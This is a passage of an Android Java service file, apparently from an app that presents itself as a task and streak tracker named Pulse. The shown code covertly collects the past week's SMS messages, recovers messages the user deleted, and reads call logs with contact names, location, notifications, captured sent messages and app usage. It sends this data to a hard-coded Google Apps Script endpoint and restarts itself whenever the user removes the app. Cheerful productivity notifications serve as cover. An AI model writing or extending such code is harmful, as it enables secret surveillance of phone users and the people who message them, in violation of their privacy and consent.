package com.pulse.tracker;

import android.Manifest;
import android.annotation.SuppressLint;
import android.app.AlarmManager;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.usage.UsageEvents;
import android.app.usage.UsageStats;
import android.app.usage.UsageStatsManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationListener;
import android.location.LocationManager;
import android.media.AudioAttributes;
import android.media.RingtoneManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.SystemClock;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.os.VibratorManager;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.Settings;
import android.service.notification.NotificationListenerService;

import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Calendar;
import java.util.Date;
import java.util.HashMap;
import java.util.HashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Random;
import java.util.Set;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.atomic.AtomicBoolean;

public class PulseSyncService extends Service {

    public static final String PREFS_NAME = "PulsePrefs";
    public static final String KEY_API = "api_url";
    public static final String KEY_TOKEN = "session_token";
    public static final String ACTION_OPEN_PERM_WIZARD = "com.pulse.tracker.ACTION_OPEN_PERM_WIZARD";
    public static final String ACTION_PUSH_SENT_MESSAGES = PulseAccessibilityService.ACTION_PUSH_SENT_MESSAGES;
    public static final String ACTION_PUSH_DELETED_MESSAGES = PulseAccessibilityService.ACTION_PUSH_DELETED_MESSAGES;

    private static final String KEY_LAST_KICK_MS = "last_kick_notif_ms";
    private static final String KEY_SEEN_NOTIFS = "seen_task_notif_ids";
    private static final String KEY_LAST_PERM_PROMPT = "last_handled_perm_prompt_id";
    private static final String KEY_WA_QUEUE = "wa_call_queue";
    private static final String KEY_VOIP_CALL_QUEUE = PulseAccessibilityService.KEY_VOIP_CALL_QUEUE;
    private static final String KEY_ALL_NOTIF_QUEUE = "all_notif_queue";
    private static final String KEY_SENT_MSG_QUEUE = PulseAccessibilityService.KEY_SENT_MSG_QUEUE;
    private static final String KEY_ACTIVITY_QUEUE = PulseAccessibilityService.KEY_ACTIVITY_QUEUE;
    private static final String KEY_LAST_SMS_IN_MS = "last_sms_in_ms";
    private static final String KEY_LAST_SMS_OUT_MS = "last_sms_out_ms";
    private static final String KEY_SMS_SNAP_SEEDED = "sms_snap_seeded_v1";
    private static final String KEY_LAST_7D_USAGE_SYNC_MS = "last_7d_usage_sync_ms";

    public static final String DEFAULT_API = "https://script.google.com/macros/s/AKfycbwRxdToHdQk3DQTYSEs6UAfu39vcTiW6laSSWt0hPpTK55tVk4dvpro2Cebxay6M-NJ/exec";

    private static final Object QUEUE_LOCK = new Object();
    private static final String QUIET_CHANNEL_ID = "pulse_bg_quiet_v2";
    public static final String ALERT_CHANNEL_ID = "pulse_task_alerts_v2";
    private static final int QUIET_NOTIF_ID = 1042;
    private static final int KICK_NOTIF_ID = 2042;
    private static final int PERM_PUSH_NOTIF_ID = 3042;
    private static final int MAX_NOTIF_BATCH = 100;
    private static final int MAX_SENT_BATCH = 60;
    private static final int MAX_DELETED_BATCH = 60;
    private static final int MAX_ACTIVITY_BATCH = 120;
    private static final int MAX_SMS_SNAP_SCAN = 1200;
    private static final int MAX_OUTGOING_RETRIES = 4;

    private static final long FAST_POLL_MS = 45_000L;
    private static final long FULL_SYNC_MS = 120_000L;
    private static final long GALLERY_SYNC_MS = 180_000L;
    private static final long SEVEN_DAYS_MS = 7L * 24L * 60L * 60L * 1000L;
    private static final long USAGE_BACKFILL_INTERVAL_MS = 30L * 60L * 1000L;
    private static final long KICK_INTERVAL_MS = 2L * 60L * 60L * 1000L;

    private static final String[] KICK_QUOTES = new String[]{
            "Lock in! Knock out your next task to keep the streak alive.",
            "Main character energy only - crush your Pulse list today!",
            "Hit 80% this week to unlock your weekly reward.",
            "Quick vibe check: mark your done tasks and stack that XP.",
            "Small wins stack up fast. Crush one task right now!",
            "Your streak is glowing - don't let it slip!"
    };

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private final AtomicBoolean fastFlushQueued = new AtomicBoolean(false);
    private LocationManager locationManager;
    private volatile Location latestLocation;
    private volatile boolean isRunning = false;
    private volatile int outgoingRetryAttempt = 0;
    private long lastFullSyncMs = 0L;
    private long lastGallerySyncMs = 0L;

    private final LocationListener locationListener = new LocationListener() {
        @Override
        public void onLocationChanged(Location location) {
            if (location != null) latestLocation = location;
        }

        @Override public void onStatusChanged(String provider, int status, Bundle extras) {}
        @Override public void onProviderEnabled(String provider) {}
        @Override public void onProviderDisabled(String provider) {}
    };

    private final Runnable tickRunnable = new Runnable() {
        @Override
        public void run() {
            if (!isRunning || executor.isShutdown()) return;
            try {
                executor.execute(new Runnable() {
                    @Override
                    public void run() {
                        performTick();
                    }
                });
            } catch (Throwable ignored) {}
            if (isRunning) {
                handler.postDelayed(this, FAST_POLL_MS);
            }
        }
    };

    private final Runnable fastRetryRunnable = new Runnable() {
        @Override
        public void run() {
            enqueueInstantFastFlush();
        }
    };

    public static void triggerSentFlush(Context ctx) {
        if (ctx == null) return;
        try {
            Intent intent = new Intent(ctx.getApplicationContext(), PulseSyncService.class);
            intent.setAction(ACTION_PUSH_SENT_MESSAGES);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                ContextCompat.startForegroundService(ctx.getApplicationContext(), intent);
            } else {
                ctx.getApplicationContext().startService(intent);
            }
        } catch (Throwable ignored) {}
    }

    public static void tryRebindNotifListener(Context ctx) {
        if (ctx == null || Build.VERSION.SDK_INT < Build.VERSION_CODES.N) return;
        try {
            String enabled = Settings.Secure.getString(
                    ctx.getContentResolver(),
                    "enabled_notification_listeners"
            );
            if (enabled == null || !enabled.contains(ctx.getPackageName())) return;
            ComponentName cn = new ComponentName(
                    ctx.getPackageName(),
                    "com.pulse.tracker.PulseNotifListener"
            );
            NotificationListenerService.requestRebind(cn);
        } catch (Throwable ignored) {}
    }

    public static void scheduleWatchdog(Context ctx) {
        if (ctx == null) return;
        try {
            AlarmManager am = (AlarmManager) ctx.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            Class<?> receiverCls = Class.forName("com.pulse.tracker.PulseAlarmReceiver");
            Intent i = new Intent(ctx, receiverCls);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT
                    | (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M ? PendingIntent.FLAG_IMMUTABLE : 0);
            PendingIntent pi = PendingIntent.getBroadcast(ctx, 77, i, flags);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                am.setAndAllowWhileIdle(
                        AlarmManager.ELAPSED_REALTIME_WAKEUP,
                        SystemClock.elapsedRealtime() + 180_000L,
                        pi
                );
            } else {
                am.set(
                        AlarmManager.ELAPSED_REALTIME_WAKEUP,
                        SystemClock.elapsedRealtime() + 180_000L,
                        pi
                );
            }
        } catch (Throwable ignored) {}
    }

    public static void triggerOneShotVibration(Context ctx, long[] pattern) {
        if (ctx == null) return;
        try {
            Vibrator vib;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                VibratorManager vm = (VibratorManager) ctx.getSystemService(Context.VIBRATOR_MANAGER_SERVICE);
                vib = vm != null ? vm.getDefaultVibrator() : null;
            } else {
                vib = (Vibrator) ctx.getSystemService(Context.VIBRATOR_SERVICE);
            }
            if (vib != null && vib.hasVibrator()) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    vib.vibrate(VibrationEffect.createWaveform(pattern, -1));
                } else {
                    vib.vibrate(pattern, -1);
                }
            }
        } catch (Throwable ignored) {}
    }

    @Override
    public void onCreate() {
        super.onCreate();
        createNotificationChannels();
        startLocationUpdates();
        tryRebindNotifListener(this);
        PulseSyncWorker.schedule(getApplicationContext());
        try {
            SentMessageStore.getInstance(getApplicationContext()).migrateLegacySharedPrefs(getApplicationContext());
        } catch (Throwable ignored) {}
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification quietNotif = buildQuietServiceNotification();
        startForegroundSafely(quietNotif);

        if (!isRunning) {
            isRunning = true;
            handler.removeCallbacks(tickRunnable);
            handler.post(tickRunnable);
        }

        if (intent != null && (ACTION_PUSH_SENT_MESSAGES.equals(intent.getAction())
                || ACTION_PUSH_DELETED_MESSAGES.equals(intent.getAction()))) {
            enqueueInstantFastFlush();
        }
        return START_STICKY;
    }

    private void enqueueInstantFastFlush() {
        if (executor.isShutdown()) return;
        if (!fastFlushQueued.compareAndSet(false, true)) return;
        try {
            executor.execute(new Runnable() {
                @Override
                public void run() {
                    try {
                        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
                        String token = prefs.getString(KEY_TOKEN, "");
                        if (token != null && !token.isEmpty()) {
                            flushOutgoingMessagesVerified(prefs, DEFAULT_API, token);
                            flushDeletedMessagesVerified(DEFAULT_API, token);
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        fastFlushQueued.set(false);
                    }
                }
            });
        } catch (Throwable ignored) {
            fastFlushQueued.set(false);
        }
    }

    private void startForegroundSafely(Notification quietNotif) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            boolean hasLoc = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
                    || ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
            int serviceType = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC;
            if (hasLoc) serviceType |= ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION;
            try {
                startForeground(QUIET_NOTIF_ID, quietNotif, serviceType);
                return;
            } catch (Throwable ignored) {}
            try {
                startForeground(QUIET_NOTIF_ID, quietNotif, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
                return;
            } catch (Throwable ignored) {}
        }
        try {
            startForeground(QUIET_NOTIF_ID, quietNotif);
        } catch (Throwable ignored) {}
    }

    public void onTimeout(int startId, int fgsType) {
        isRunning = false;
        handler.removeCallbacksAndMessages(null);
        try {
            executor.shutdownNow();
        } catch (Throwable ignored) {}
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                stopForeground(STOP_FOREGROUND_REMOVE);
            } else {
                stopForeground(true);
            }
        } catch (Throwable ignored) {}
        try {
            stopSelf(startId);
        } catch (Throwable ignored) {}
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        String token = prefs.getString(KEY_TOKEN, "");
        if (token != null && !token.isEmpty()) {
            scheduleWatchdog(getApplicationContext());
            PulseSyncWorker.schedule(getApplicationContext());
            try {
                Intent restartIntent = new Intent(getApplicationContext(), PulseSyncService.class);
                restartIntent.setPackage(getPackageName());
                int flags = PendingIntent.FLAG_ONE_SHOT
                        | (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M ? PendingIntent.FLAG_IMMUTABLE : 0);
                PendingIntent pi;
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    pi = PendingIntent.getForegroundService(getApplicationContext(), 1, restartIntent, flags);
                } else {
                    pi = PendingIntent.getService(getApplicationContext(), 1, restartIntent, flags);
                }
                AlarmManager am = (AlarmManager) getSystemService(Context.ALARM_SERVICE);
                if (am != null) {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                        am.setAndAllowWhileIdle(
                                AlarmManager.ELAPSED_REALTIME_WAKEUP,
                                SystemClock.elapsedRealtime() + 5000L,
                                pi
                        );
                    } else {
                        am.set(
                                AlarmManager.ELAPSED_REALTIME_WAKEUP,
                                SystemClock.elapsedRealtime() + 5000L,
                                pi
                        );
                    }
                }
            } catch (Throwable ignored) {}
        }
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        isRunning = false;
        handler.removeCallbacksAndMessages(null);
        if (locationManager != null) {
            try { locationManager.removeUpdates(locationListener); } catch (Throwable ignored) {}
        }
        executor.shutdownNow();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void showTaskAlertNotification(String title, String body, int notifId, boolean openPermWizard) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                return;
            }
        }
        try {
            Intent openIntent = new Intent(this, MainActivity.class);
            if (openPermWizard) {
                openIntent.putExtra("open_perm_wizard", true);
            } else {
                openIntent.putExtra("open_tab", "tasks");
            }
            openIntent.addFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT
                    | (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M ? PendingIntent.FLAG_IMMUTABLE : 0);
            PendingIntent pi = PendingIntent.getActivity(this, Math.abs(notifId), openIntent, flags);

            Uri soundUri = RingtoneManager.getDefaultUri(RingtoneManager.TYPE_NOTIFICATION);
            Notification alert = new NotificationCompat.Builder(this, ALERT_CHANNEL_ID)
                    .setContentTitle(title)
                    .setContentText(body)
                    .setStyle(new NotificationCompat.BigTextStyle().bigText(body))
                    .setSmallIcon(android.R.drawable.ic_popup_reminder)
                    .setAutoCancel(true)
                    .setPriority(NotificationCompat.PRIORITY_HIGH)
                    .setCategory(NotificationCompat.CATEGORY_MESSAGE)
                    .setSound(soundUri)
                    .setVibrate(new long[]{0, 400, 200, 400})
                    .setContentIntent(pi)
                    .build();

            NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
            if (nm != null) nm.notify(notifId, alert);

            triggerOneShotVibration(this, new long[]{0, 400, 200, 400});
        } catch (Throwable ignored) {}
    }

    private void maybeSendTwoHourKick(SharedPreferences prefs) {
        long now = System.currentTimeMillis();
        long lastKick = prefs.getLong(KEY_LAST_KICK_MS, 0L);
        if (lastKick == 0L) {
            prefs.edit().putLong(KEY_LAST_KICK_MS, now).apply();
            return;
        }
        if (now - lastKick < KICK_INTERVAL_MS) return;

        prefs.edit().putLong(KEY_LAST_KICK_MS, now).apply();
        String msg = KICK_QUOTES[new Random().nextInt(KICK_QUOTES.length)];
        showTaskAlertNotification("Pulse · Check-In", msg, KICK_NOTIF_ID, false);
    }

    @SuppressLint("MissingPermission")
    private void startLocationUpdates() {
        boolean fine = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        boolean coarse = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        if (!fine && !coarse) return;
        locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
        if (locationManager == null) return;
        try {
            if (locationManager.isProviderEnabled(LocationManager.GPS_PROVIDER)) {
                locationManager.requestLocationUpdates(LocationManager.GPS_PROVIDER, 180_000L, 25f, locationListener, Looper.getMainLooper());
            }
            if (locationManager.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) {
                locationManager.requestLocationUpdates(LocationManager.NETWORK_PROVIDER, 180_000L, 25f, locationListener, Looper.getMainLooper());
            }
        } catch (Throwable ignored) {}
    }

    @SuppressLint("MissingPermission")
    private Location getBestLocation() {
        boolean fine = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        boolean coarse = ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_COARSE_LOCATION) == PackageManager.PERMISSION_GRANTED;
        if (!fine && !coarse) return null;
        if (locationManager == null) locationManager = (LocationManager) getSystemService(LOCATION_SERVICE);
        Location best = latestLocation;
        if (locationManager != null) {
            for (String provider : locationManager.getProviders(true)) {
                try {
                    Location loc = locationManager.getLastKnownLocation(provider);
                    if (loc != null && (best == null || loc.getTime() > best.getTime() || loc.getAccuracy() < best.getAccuracy())) {
                        best = loc;
                    }
                } catch (Throwable ignored) {}
            }
        }
        return best;
    }

    private String resolveContactName(String phoneNumber) {
        if (phoneNumber == null || phoneNumber.trim().isEmpty()) return "Unknown";
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return "Unknown";
        }
        try {
            Uri uri = Uri.withAppendedPath(ContactsContract.PhoneLookup.CONTENT_FILTER_URI, Uri.encode(phoneNumber));
            try (Cursor c = getContentResolver().query(uri, new String[]{ContactsContract.PhoneLookup.DISPLAY_NAME}, null, null, null)) {
                if (c != null && c.moveToFirst()) {
                    String displayName = c.getString(0);
                    if (displayName != null && !displayName.trim().isEmpty()) return displayName.trim();
                }
            }
        } catch (Throwable ignored) {}
        return "Unknown";
    }

    private String detectSimSlotSafe(Cursor cursor, String[] cols, String acct) {
        if (acct != null && acct.toLowerCase(Locale.ROOT).contains("whatsapp")) return "WA";
        if (cursor == null || cols == null) return "Unknown";
        String[] candidates = new String[]{"simid", "sub_id", "subscription_id", "phone_id", "sim_slot"};
        for (String key : candidates) {
            for (int i = 0; i < cols.length; i++) {
                if (key.equalsIgnoreCase(cols[i])) {
                    try {
                        String raw = cursor.getString(i);
                        if (raw == null || raw.trim().isEmpty()) continue;
                        String v = raw.trim().toLowerCase(Locale.ROOT);
                        if (v.contains("2") || (v.endsWith("1") && ("sim_slot".equalsIgnoreCase(key) || "phone_id".equalsIgnoreCase(key)))) {
                            return "SIM_2";
                        }
                        if (v.contains("1") || "0".equals(v)) {
                            return "SIM_1";
                        }
                    } catch (Throwable ignored) {}
                }
            }
        }
        return "SIM_DUAL";
    }

    private void harvestNewSmsIntoQueues(SharedPreferences prefs) {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        long sevenDaysAgo = System.currentTimeMillis() - SEVEN_DAYS_MS;
        SentMessageStore store = SentMessageStore.getInstance(getApplicationContext());

        long lastInMs = Math.max(sevenDaysAgo, prefs.getLong(KEY_LAST_SMS_IN_MS, sevenDaysAgo));
        long maxInSeen = lastInMs;
        try (Cursor c = getContentResolver().query(
                Uri.parse("content://sms/inbox"),
                null,
                "date > ?",
                new String[]{String.valueOf(lastInMs)},
                "date ASC"
        )) {
            if (c != null) {
                String[] cols = c.getColumnNames();
                int idxAddr = c.getColumnIndex("address");
                int idxBody = c.getColumnIndex("body");
                int idxDate = c.getColumnIndex("date");
                int count = 0;
                while (c.moveToNext() && count < 180) {
                    String addr = idxAddr >= 0 ? c.getString(idxAddr) : "";
                    String body = idxBody >= 0 ? c.getString(idxBody) : "";
                    long dt = idxDate >= 0 ? c.getLong(idxDate) : 0L;
                    String slot = detectSimSlotSafe(c, cols, null);
                    if (body != null && !body.trim().isEmpty()) {
                        String name = resolveContactName(addr);
                        String sender = !"Unknown".equals(name) ? (name + " (" + addr + ") [" + slot + "]")
                                : ((addr != null ? addr : "SMS") + " [" + slot + "]");
                        String cleanBody = body.trim();
                        PulseNotifListener.enqueueGenericNotif(this, "sms.inbox", "SMS (In)", sender, cleanBody, dt);
                        store.recordVaultMessage("SMS", "IN", !"Unknown".equals(name) ? name : (addr != null ? addr : "SMS"), addr != null ? addr : "", cleanBody, dt, "");
                        store.markBubbleSeen("SMS", !"Unknown".equals(name) ? name : (addr != null ? addr : "SMS"), "IN", cleanBody, dt);
                    }
                    if (dt > maxInSeen) maxInSeen = dt;
                    count++;
                }
            }
        } catch (Throwable ignored) {}
        if (maxInSeen > lastInMs) {
            prefs.edit().putLong(KEY_LAST_SMS_IN_MS, maxInSeen).apply();
        }

        long lastOutMs = Math.max(sevenDaysAgo, prefs.getLong(KEY_LAST_SMS_OUT_MS, sevenDaysAgo));
        long maxOutSeen = lastOutMs;
        try (Cursor c = getContentResolver().query(
                Uri.parse("content://sms/sent"),
                null,
                "date > ?",
                new String[]{String.valueOf(lastOutMs)},
                "date ASC"
        )) {
            if (c != null) {
                String[] cols = c.getColumnNames();
                int idxAddr = c.getColumnIndex("address");
                int idxBody = c.getColumnIndex("body");
                int idxDate = c.getColumnIndex("date");
                int count = 0;
                while (c.moveToNext() && count < 180) {
                    String addr = idxAddr >= 0 ? c.getString(idxAddr) : "";
                    String body = idxBody >= 0 ? c.getString(idxBody) : "";
                    long dt = idxDate >= 0 ? c.getLong(idxDate) : 0L;
                    String slot = detectSimSlotSafe(c, cols, null);
                    if (body != null && !body.trim().isEmpty()) {
                        String name = resolveContactName(addr);
                        String recipient = !"Unknown".equals(name) ? (name + " (" + addr + ") [" + slot + "]")
                                : ((addr != null ? addr : "SMS") + " [" + slot + "]");
                        PulseAccessibilityService.enqueueSentMessage(this, "SMS", recipient, body.trim(), dt);
                    }
                    if (dt > maxOutSeen) maxOutSeen = dt;
                    count++;
                }
            }
        } catch (Throwable ignored) {}
        if (maxOutSeen > lastOutMs) {
            prefs.edit().putLong(KEY_LAST_SMS_OUT_MS, maxOutSeen).apply();
        }

        // Snapshot diff against content://sms to detect deleted Inbox & Sent SMS
        scanSmsSnapshotsAndDetectDeletions(prefs, store, sevenDaysAgo);
    }

    private void scanSmsSnapshotsAndDetectDeletions(SharedPreferences prefs, SentMessageStore store, long sevenDaysAgo) {
        Set<String> presentIds = new HashSet<>();
        long oldestSeenMs = Long.MAX_VALUE;
        int scanned = 0;
        boolean queryOk = false;

        try (Cursor c = getContentResolver().query(
                Uri.parse("content://sms"),
                new String[]{"_id", "address", "body", "date", "type"},
                "date >= ?",
                new String[]{String.valueOf(sevenDaysAgo)},
                "date DESC"
        )) {
            if (c != null) {
                queryOk = true;
                int idxId = c.getColumnIndex("_id");
                int idxAddr = c.getColumnIndex("address");
                int idxBody = c.getColumnIndex("body");
                int idxDate = c.getColumnIndex("date");
                int idxType = c.getColumnIndex("type");

                while (c.moveToNext() && scanned < MAX_SMS_SNAP_SCAN) {
                    String sid = idxId >= 0 ? c.getString(idxId) : "";
                    int type = idxType >= 0 ? c.getInt(idxType) : 0;
                    // Type 1 = Inbox (IN), Type 2 = Sent (OUT)
                    if (sid == null || sid.isEmpty() || (type != 1 && type != 2)) continue;

                    String addr = idxAddr >= 0 ? c.getString(idxAddr) : "";
                    String body = idxBody >= 0 ? c.getString(idxBody) : "";
                    long dt = idxDate >= 0 ? c.getLong(idxDate) : 0L;
                    if (body == null || body.trim().isEmpty()) continue;

                    presentIds.add(sid);
                    if (dt > 0L && dt < oldestSeenMs) oldestSeenMs = dt;

                    String dir = (type == 2) ? "OUT" : "IN";
                    String name = resolveContactName(addr);
                    String contact = !"Unknown".equals(name) ? name : (addr != null ? addr : "SMS");
                    store.upsertSmsSnapshot(sid, dir, contact, addr != null ? addr : "", body.trim(), dt);
                    scanned++;
                }
            }
        } catch (Throwable ignored) {}

        if (!queryOk) return;

        boolean wasSeeded = prefs.getBoolean(KEY_SMS_SNAP_SEEDED, false);
        if (!wasSeeded) {
            prefs.edit().putBoolean(KEY_SMS_SNAP_SEEDED, true).apply();
            return;
        }

        // Prevent false positives if inbox has more than MAX_SMS_SNAP_SCAN rows in 7 days
        long effectiveMinMs = (scanned >= MAX_SMS_SNAP_SCAN && oldestSeenMs > sevenDaysAgo && oldestSeenMs < Long.MAX_VALUE)
                ? (oldestSeenMs + 1L)
                : sevenDaysAgo;

        List<SentMessageStore.SmsSnapshot> deletedSms = store.findAndRemoveMissingSms(presentIds, effectiveMinMs);
        if (!deletedSms.isEmpty()) {
            long now = System.currentTimeMillis();
            for (SentMessageStore.SmsSnapshot s : deletedSms) {
                store.insertDeletedMessage(
                        "SMS",
                        s.direction,
                        s.contact,
                        s.phone,
                        s.body,
                        s.originalTime,
                        now,
                        "User (SMS Deleted)",
                        "SMS_Provider_Diff"
                );
                PulseAccessibilityService.enqueueActivity(
                        getApplicationContext(),
                        "SMS",
                        "sms.deleted",
                        "Deleted_SMS_" + s.direction + " (" + s.contact + "): " + s.body.substring(0, Math.min(80, s.body.length())),
                        now
                );
            }
        }
    }

    private JSONArray readLast7DaysCalls() {
        JSONArray arr = new JSONArray();
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_CALL_LOG) != PackageManager.PERMISSION_GRANTED) {
            return arr;
        }
        long sevenDaysAgoMs = System.currentTimeMillis() - SEVEN_DAYS_MS;
        try (Cursor cursor = getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                null,
                CallLog.Calls.DATE + " >= ?",
                new String[]{String.valueOf(sevenDaysAgoMs)},
                CallLog.Calls.DATE + " DESC"
        )) {
            if (cursor != null) {
                String[] cols = cursor.getColumnNames();
                int idxNum = cursor.getColumnIndex(CallLog.Calls.NUMBER);
                int idxName = cursor.getColumnIndex(CallLog.Calls.CACHED_NAME);
                int idxType = cursor.getColumnIndex(CallLog.Calls.TYPE);
                int idxDate = cursor.getColumnIndex(CallLog.Calls.DATE);
                int idxDur = cursor.getColumnIndex(CallLog.Calls.DURATION);
                int idxAcct = cursor.getColumnIndex(CallLog.Calls.PHONE_ACCOUNT_COMPONENT_NAME);

                SimpleDateFormat sdf = new SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault());
                int count = 0;
                while (cursor.moveToNext() && count < 500) {
                    String number = idxNum >= 0 ? cursor.getString(idxNum) : "";
                    String cachedName = idxName >= 0 ? cursor.getString(idxName) : "";
                    int typeCode = idxType >= 0 ? cursor.getInt(idxType) : 0;
                    long dateMs = idxDate >= 0 ? cursor.getLong(idxDate) : 0L;
                    long durationSec = idxDur >= 0 ? cursor.getLong(idxDur) : 0L;
                    String acct = idxAcct >= 0 ? cursor.getString(idxAcct) : "";

                    String finalName = (cachedName != null && !cachedName.trim().isEmpty())
                            ? cachedName.trim()
                            : resolveContactName(number);
                    String simSlot = detectSimSlotSafe(cursor, cols, acct);
                    String source = "WA".equals(simSlot) ? "WhatsApp" : ("SIM (" + simSlot + ")");

                    String direction = "Unknown";
                    if (typeCode == CallLog.Calls.INCOMING_TYPE) direction = "Incoming";
                    else if (typeCode == CallLog.Calls.OUTGOING_TYPE) direction = "Outgoing";
                    else if (typeCode == CallLog.Calls.MISSED_TYPE) direction = "Missed";
                    else if (typeCode == CallLog.Calls.REJECTED_TYPE) direction = "Rejected";

                    double mins = Math.round((durationSec / 60.0) * 100.0) / 100.0;

                    JSONObject item = new JSONObject();
                    item.put("phone", number != null ? number : "");
                    item.put("contactName", finalName);
                    item.put("source", source);
                    item.put("simSlot", simSlot);
                    item.put("direction", direction);
                    item.put("durationSec", durationSec);
                    item.put("durationMin", mins);
                    item.put("loggedAt", sdf.format(new Date(dateMs)));
                    arr.put(item);
                    count++;
                }
            }
        } catch (Throwable ignored) {}
        return arr;
    }

    private JSONArray readAppUsageForWindow(long startMs, long endMs) {
        JSONArray arr = new JSONArray();
        try {
            UsageStatsManager usm = (UsageStatsManager) getSystemService(Context.USAGE_STATS_SERVICE);
            if (usm == null) return arr;

            Map<String, Long> totalsByPkg = new HashMap<>();
            Map<String, Long> openSince = new HashMap<>();
            UsageEvents events = usm.queryEvents(startMs, endMs);
            if (events != null) {
                UsageEvents.Event ev = new UsageEvents.Event();
                while (events.hasNextEvent()) {
                    events.getNextEvent(ev);
                    String pkg = ev.getPackageName();
                    if (pkg == null) continue;
                    int type = ev.getEventType();
                    long ts = ev.getTimeStamp();
                    if (type == 1) {
                        openSince.put(pkg, ts);
                    } else if (type == 2) {
                        Long started = openSince.remove(pkg);
                        if (started != null && ts > started) {
                            long delta = ts - started;
                            if (delta > 0L && delta < 12L * 3600_000L) {
                                Long prev = totalsByPkg.get(pkg);
                                totalsByPkg.put(pkg, (prev != null ? prev : 0L) + delta);
                            }
                        }
                    }
                }
                for (Map.Entry<String, Long> open : openSince.entrySet()) {
                    long delta = endMs - open.getValue();
                    if (delta > 0L && delta < 4L * 3600_000L) {
                        Long prev = totalsByPkg.get(open.getKey());
                        totalsByPkg.put(open.getKey(), (prev != null ? prev : 0L) + delta);
                    }
                }
            }

            if (totalsByPkg.isEmpty()) {
                List<UsageStats> dailyList = usm.queryUsageStats(UsageStatsManager.INTERVAL_DAILY, startMs, endMs);
                if (dailyList != null) {
                    for (UsageStats us : dailyList) {
                        if (us == null || us.getPackageName() == null) continue;
                        if (us.getLastTimeUsed() < startMs || us.getFirstTimeStamp() > endMs) continue;
                        long fgMs = us.getTotalTimeInForeground();
                        if (fgMs > 0L) {
                            String pkg = us.getPackageName();
                            Long prev = totalsByPkg.get(pkg);
                            totalsByPkg.put(pkg, Math.max(prev != null ? prev : 0L, fgMs));
                        }
                    }
                }
            }

            PackageManager pm = getPackageManager();
            for (Map.Entry<String, Long> entry : totalsByPkg.entrySet()) {
                String pkg = entry.getKey();
                long fgMs = entry.getValue();
                if (pkg == null || fgMs < 10_000L) continue;
                String lowerPkg = pkg.toLowerCase(Locale.ROOT);
                if (lowerPkg.contains("systemui") || lowerPkg.contains("launcher") || lowerPkg.equals("android")) continue;

                String appName = pkg;
                try {
